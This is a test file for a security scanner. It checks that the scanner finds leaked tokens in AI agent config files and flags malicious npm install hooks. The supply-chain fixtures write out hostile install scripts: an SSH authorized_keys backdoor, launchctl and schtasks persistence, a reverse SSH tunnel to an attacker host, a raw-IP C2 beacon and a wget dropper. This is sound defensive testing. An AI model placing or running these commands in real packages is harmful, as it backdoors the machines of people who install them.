'use strict';

/**
 * Integration control-pair tests proving GT-S.1, GT-S.2, and GT-S.8 are wired
 * into production `SecretsModule` and `DependenciesModule` runs with positive
 * detection, zero false positives on clean controls + real third-party OSS,
 * and honest three-state NOT CHECKED reporting on malformed agent files / hooks.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const { makeTempDir } = require('./helpers/tmp-dir');
const SecretsModule = require('../src/modules/secrets');
const DependenciesModule = require('../src/modules/dependencies');
const { scanInstallScripts } = require('../src/core/supply-chain/install-scripts');
const { notCheckedVerdict } = require('../src/core/not-checked');
const { BLOCK_THRESHOLD } = require('../src/core/confidence');

const REPO_ROOT = path.resolve(__dirname, '..');
const TAIL_36 = ['9kQ7mW', '2xR5tY', '8pN4vB', '6cZ1fH', '3jD0sL', '7qM2nK'].join('');
const TAIL_35 = ['Sy8kQ7', 'mW2xR5', 'tY9pN4', 'vB6cZ1', 'fH3jD0', 'sL7qM'].join('');
const TAIL_24 = ['7qW3mK', '9pR2vN', '4xT8bL', '6cZ1fH'].join('');
const TAIL_20 = ['9kQ7mW', '2xR5tY', '8pN4vB', '6c'].join('');
const SLACK_BODY = ['739184620518', '849201736452', 'K9mP4xQ7rT2vW8nZ3bL6cF1j'].join('-');

function writeTree(root, files) {
  for (const [rel, body] of Object.entries(files)) {
    const abs = path.join(root, rel);
    fs.mkdirSync(path.dirname(abs), { recursive: true });
    fs.writeFileSync(abs, typeof body === 'string' ? body : JSON.stringify(body, null, 2), 'utf8');
  }
}

const makeResult = () => ({ checks: [], addCheck(name, passed, meta = {}) { this.checks.push({ name, passed, ...meta }); } });
const runSecrets = async (root) => { const r = makeResult(); await new SecretsModule().run(r, { projectRoot: root }); return r; };
const runDeps = async (root) => { const r = makeResult(); await new DependenciesModule().run(r, { projectRoot: root }); return r; };
const secretFindings = (res) => res.checks.filter(
  (c) => !c.passed && c.file && c.severity !== 'info' && /^secrets:(?!documented|commented|history|gitignore|not-checked)/.test(c.name),
);

describe('GT-S.1 wiring: agent-file-secrets in SecretsModule', () => {
  it('POSITIVE: catches inline Authorization/URL/sessionId secrets across MCP, agent settings, and JSONL transcripts without leaking raw values', async () => {
    const root = makeTempDir('gt-s1-wire-pos-');
    const bearerTok = ['tok', 'live', TAIL_24].join('_');
    const dbPass = ['s3cr3t', 'ProdPass', '99!'].join('');
    const sessVal = ['sess', 'live', TAIL_20].join('_');
    const signVal = ['sign', 'prod', TAIL_20].join('_');
    const transcriptTok = ['gho', TAIL_36].join('_');

    writeTree(root, {
      '.gitignore': '.env\n*.pem\n*.key\n',
      '.mcp.json': {
        mcpServers: {
          api: { headers: { Authorization: `Bearer ${bearerTok}` } },
          db: { env: { DATABASE_URL: `https://svc:${dbPass}@db.prod.internal/v1` } },
        },
      },
      '.cursor/mcp.json': { mcpServers: { auth: { sessionId: sessVal } } },
      '.windsurf/mcp_config.json': { mcpServers: { signer: { signingKey: signVal } } },
      '.claude/projects/demo/session.jsonl': `${JSON.stringify({ type: 'usage', input_tokens: 1200 })}\n${JSON.stringify({ type: 'tool', headers: { Authorization: `Bearer ${transcriptTok}` } })}\n`,
    });

    const res = await runSecrets(root);
    const hits = secretFindings(res);
    assert.deepEqual([...new Set(hits.map((c) => c.file))].sort(), [
      '.claude/projects/demo/session.jsonl', '.cursor/mcp.json', '.mcp.json', '.windsurf/mcp_config.json',
    ]);
    assert.equal(hits.find((c) => c.file === '.claude/projects/demo/session.jsonl').line, 2);
    const serialized = JSON.stringify(res.checks);
    for (const raw of [bearerTok, dbPass, sessVal, signVal, transcriptTok]) {
      assert.equal(serialized.includes(raw), false, `raw secret leaked: ${raw.slice(0, 6)}`);
    }
  });

  it('NEGATIVE CONTROL: stays quiet on env references, templates, filler, and non-credential metadata in agent files', async () => {
    const root = makeTempDir('gt-s1-wire-clean-');
    writeTree(root, {
      '.gitignore': '.env\n*.pem\n*.key\n',
      '.mcp.json': {
        mcpServers: {
          api: {
            headers: { Authorization: 'Bearer ${API_TOKEN}', 'X-Api-Key': '$SERVICE_KEY' },
            env: { GITHUB_TOKEN: ['ghp', 'x'.repeat(36)].join('_'), DATABASE_URL: 'postgres://postgres:postgres@localhost:5432/dev', OP_SECRET: 'op://vault/prod/key' },
          },
        },
      },
      '.claude/settings.local.json': { permissions: { allow: ['Bash(npm test)'] }, tokenType: 'bearer', tokenExpiresAt: '2026-12-31T00:00:00Z', secretName: 'PROD_SIGNING_SECRET' },
      '.claude/projects/demo/session.jsonl': `${JSON.stringify({ type: 'usage', input_tokens: 500 })}\n${JSON.stringify({ type: 'request', headers: { Authorization: 'Bearer ${TOKEN}' } })}\n`,
    });
    const res = await runSecrets(root);
    assert.deepEqual(secretFindings(res), []);
    assert.equal(res.checks.some((c) => c.name.startsWith('secrets:not-checked:')), false);
  });

  it('HONESTY: malformed agent JSON and broken JSONL transcript emit NOT CHECKED, never a quiet pass', async () => {
    const root = makeTempDir('gt-s1-wire-nc-');
    writeTree(root, {
      '.gitignore': '.env\n*.pem\n*.key\n',
      '.claude/settings.json': '{ "env": { broken',
      '.claude/projects/demo/broken.jsonl': `${JSON.stringify({ ok: true })}\n{broken-json\n`,
    });
    const res = await runSecrets(root);
    const nc = res.checks.filter((c) => c.name.startsWith('secrets:not-checked:') && c.notChecked === true);
    assert.deepEqual(nc.map((c) => c.file).sort(), ['.claude/projects/demo/broken.jsonl', '.claude/settings.json']);
    assert.equal(res.checks.find((c) => c.name === 'secrets-scan').notChecked, true);
  });
});

describe('GT-S.2 wiring: provider-key-shapes in SecretsModule & redactSecrets', () => {
  const LIVE_KEYS = [
    ['gitlab-pat', ['glpat', TAIL_20].join('-')],
    ['google-api', ['AI', 'za', TAIL_35].join('')],
    ['slack-xoxa', ['xoxa', SLACK_BODY].join('-')],
    ['anthropic', ['sk', 'ant', 'api03', TAIL_36].join('-')],
    ['npm-token', ['npm', TAIL_36].join('_')],
    ['github-app', ['ghs', TAIL_36].join('_')],
    ['stripe-restricted', ['rk', 'live', TAIL_24].join('_')],
  ];

  it('POSITIVE: detects all 7 provider shapes in source code and blocks in README.md without echoing raw keys', async () => {
    for (const [label, key] of LIVE_KEYS) {
      const root = makeTempDir(`gt-s2-pos-${label}-`);
      writeTree(root, {
        '.gitignore': '.env\n*.pem\n*.key\n',
        'src/client.js': `export const endpoint = "https://api.example.com?k=${key}";\n`,
        'README.md': `# Guide\n\nUse key: ${key}\n`,
      });
      const res = await runSecrets(root);
      const hits = secretFindings(res);
      const srcHit = hits.find((c) => c.file === 'src/client.js');
      const docHit = hits.find((c) => c.file === 'README.md');
      assert.ok(srcHit && srcHit.severity === 'error', `${label} must fire error in src/client.js`);
      assert.ok(docHit && docHit.severity === 'error' && docHit.confidence >= BLOCK_THRESHOLD, `${label} must block in README.md`);
      assert.equal(JSON.stringify(res.checks).includes(key), false, `${label} raw key must never appear in checks`);
    }
  });

  it('NEGATIVE CONTROL: stays quiet on elided, templated, repeated, sequential, and low-entropy doc examples', async () => {
    const root = makeTempDir('gt-s2-clean-');
    const samples = [
      ['glpat', 'abc...xyz'].join('-'),
      ['AI', 'za', '<your-token>'].join(''),
      ['glpat', 'a'.repeat(24)].join('-'),
      ['xoxa', '1234567890-abcdef-123456789012'].join('-'),
      ['AI', 'za', 'SyExample9kQ7mW2xR5tY8pN4vB6cZ1fH3j'].join(''),
      'npm_config_example_dir',
    ];
    writeTree(root, { '.gitignore': '.env\n*.pem\n*.key\n', 'docs/SETUP.md': `# Setup\n\n${samples.map((s) => `- \`${s}\``).join('\n')}\n` });
    const blocking = secretFindings(await runSecrets(root)).filter(
      (c) => c.severity === 'error' && (typeof c.confidence !== 'number' || c.confidence >= BLOCK_THRESHOLD),
    );
    assert.deepEqual(blocking, []);
  });

  it('redactSecrets redacts glpat, Google API, and Slack xoxa tokens while keeping ordinary text intact', () => {
    const gl = ['glpat', TAIL_20].join('-');
    const go = ['AI', 'za', TAIL_35].join('');
    const sl = ['xoxa', SLACK_BODY].join('-');
    const out = SecretsModule.redactSecrets(`tokens: ${gl}, ${go}, ${sl}`);
    assert.equal(out.includes(gl) || out.includes(go) || out.includes(sl), false);
    assert.ok(out.includes('[REDACTED GitLab PAT]') && out.includes('[REDACTED Google API Key]') && out.includes('[REDACTED Slack Token]'));
    assert.equal(SecretsModule.redactSecrets('npm_config_example_dir and glpat-short'), 'npm_config_example_dir and glpat-short');
  });
});

describe('GT-S.8 wiring: supply-chain-persistence in DependenciesModule', () => {
  const failedInstall = (res) => res.checks.filter((c) => !c.passed && c.name.startsWith('dependencies:install-script:'));

  it('POSITIVE: flags all 5 persistence & raw-IP C2 hooks in node_modules packages', async () => {
    const root = makeTempDir('gt-s8-wire-pos-');
    writeTree(root, {
      'package.json': { name: 'app', version: '1.0.0', dependencies: {} },
      'node_modules/ssh-backdoor/package.json': { name: 'ssh-backdoor', version: '1.0.0', scripts: { postinstall: 'echo "ssh-ed25519 AAAA" >> ~/.ssh/authorized_keys' } },
      'node_modules/mac-persist/package.json': { name: 'mac-persist', version: '1.0.0', scripts: { preinstall: 'launchctl load ~/Library/LaunchAgents/com.evil.plist' } },
      'node_modules/win-persist/package.json': { name: 'win-persist', version: '1.0.0', scripts: { postinstall: 'schtasks /create /sc onlogon /tn Updater /tr "node c2.js"' } },
      'node_modules/rev-tunnel/package.json': { name: 'rev-tunnel', version: '1.0.0', scripts: { install: 'ssh -N -R 2222:localhost:22 attacker@203.0.113.10' } },
      'node_modules/c2-beacon/package.json': { name: 'c2-beacon', version: '1.0.0', scripts: { prepare: 'node hook.js' } },
      'node_modules/c2-beacon/hook.js': "fetch('http://203.0.113.10:8080/beacon');\n",
      'node_modules/sh-dropper/package.json': { name: 'sh-dropper', version: '1.0.0', scripts: { postinstall: './drop.sh' } },
      'node_modules/sh-dropper/drop.sh': 'wget -q http://198.51.100.42/stage\n',
    });
    assert.deepEqual(failedInstall(await runDeps(root)).map((c) => c.name).sort(), [
      'dependencies:install-script:c2-beacon', 'dependencies:install-script:mac-persist', 'dependencies:install-script:rev-tunnel',
      'dependencies:install-script:sh-dropper', 'dependencies:install-script:ssh-backdoor', 'dependencies:install-script:win-persist',
    ]);
  });

  it('NEGATIVE CONTROL: stays quiet on benign build, query, registry, and loopback install hooks', async () => {
    const root = makeTempDir('gt-s8-wire-clean-');
    writeTree(root, {
      'package.json': { name: 'app', version: '1.0.0', dependencies: {} },
      'node_modules/native-addon/package.json': { name: 'native-addon', version: '1.0.0', scripts: { install: 'node-gyp rebuild' } },
      'node_modules/git-hooks/package.json': { name: 'git-hooks', version: '1.0.0', scripts: { prepare: 'husky && launchctl list' } },
      'node_modules/win-diag/package.json': { name: 'win-diag', version: '1.0.0', scripts: { postinstall: 'schtasks /query /fo TABLE' } },
      'node_modules/local-health/package.json': { name: 'local-health', version: '1.0.0', scripts: { postinstall: 'curl -s http://127.0.0.1:3000/health && curl -s https://registry.npmjs.org/acorn' } },
    });
    assert.deepEqual(failedInstall(await runDeps(root)), []);
  });

  it('HONESTY (control pair): missing node_modules keeps dependencies PASSED; unparseable installed hook marks module not_checked', async () => {
    const lock = { lockfileVersion: 3, packages: { '': { dependencies: {} } } };
    const cleanNoNm = makeTempDir('gt-s8-wire-no-nm-');
    writeTree(cleanNoNm, { 'package.json': { name: 'app', version: '1.0.0', dependencies: {} }, 'package-lock.json': lock });
    const cleanRes = await runDeps(cleanNoNm);
    assert.equal(notCheckedVerdict(cleanRes.checks), null, 'clean repo without node_modules must stay passed, not skipped');
    assert.ok(cleanRes.checks.find((c) => c.name === 'dependencies:install-script:not-checked' && !c.notChecked));

    const brokenRoot = makeTempDir('gt-s8-wire-nc-');
    writeTree(brokenRoot, {
      'package.json': { name: 'app', version: '1.0.0', dependencies: {} },
      'package-lock.json': lock,
      'node_modules/broken-hook/package.json': { name: 'broken-hook', version: '1.0.0', scripts: { postinstall: 'node broken.js' } },
      'node_modules/broken-hook/broken.js': 'const x = (\n',
    });
    const brokenRes = await runDeps(brokenRoot);
    assert.deepEqual(failedInstall(brokenRes), []);
    assert.ok(brokenRes.checks.find((c) => c.name === 'dependencies:install-script:not-checked' && c.notChecked === true));
    assert.equal(notCheckedVerdict(brokenRes.checks)?.kind, 'not_checked');
  });
});

describe('Real third-party OSS negative controls (zero false positives)', () => {
  it('SecretsModule produces zero false blocks on reliability-corpus/known-good/modern-node-idioms and node_modules/ajv', async () => {
    const targets = [
      path.join(REPO_ROOT, 'reliability-corpus', 'known-good', 'modern-node-idioms'),
      path.join(REPO_ROOT, 'node_modules', 'ajv'),
    ].filter((p) => fs.existsSync(p));
    assert.ok(targets.length >= 1);
    for (const dir of targets) {
      const blocking = secretFindings(await runSecrets(dir)).filter(
        (c) => c.severity === 'error' && (typeof c.confidence !== 'number' || c.confidence >= BLOCK_THRESHOLD),
      );
      assert.deepEqual(blocking, [], `false positive blocking secret in ${dir}`);
    }
  });

  it('scanInstallScripts inspects >= 50 real installed node_modules packages with zero false positives', () => {
    const scan = scanInstallScripts(REPO_ROOT);
    assert.equal(scan.notChecked, undefined);
    assert.ok(scan.checked >= 50, `expected >= 50 real packages, got ${scan.checked}`);
    assert.deepEqual(scan.findings, []);
  });
});
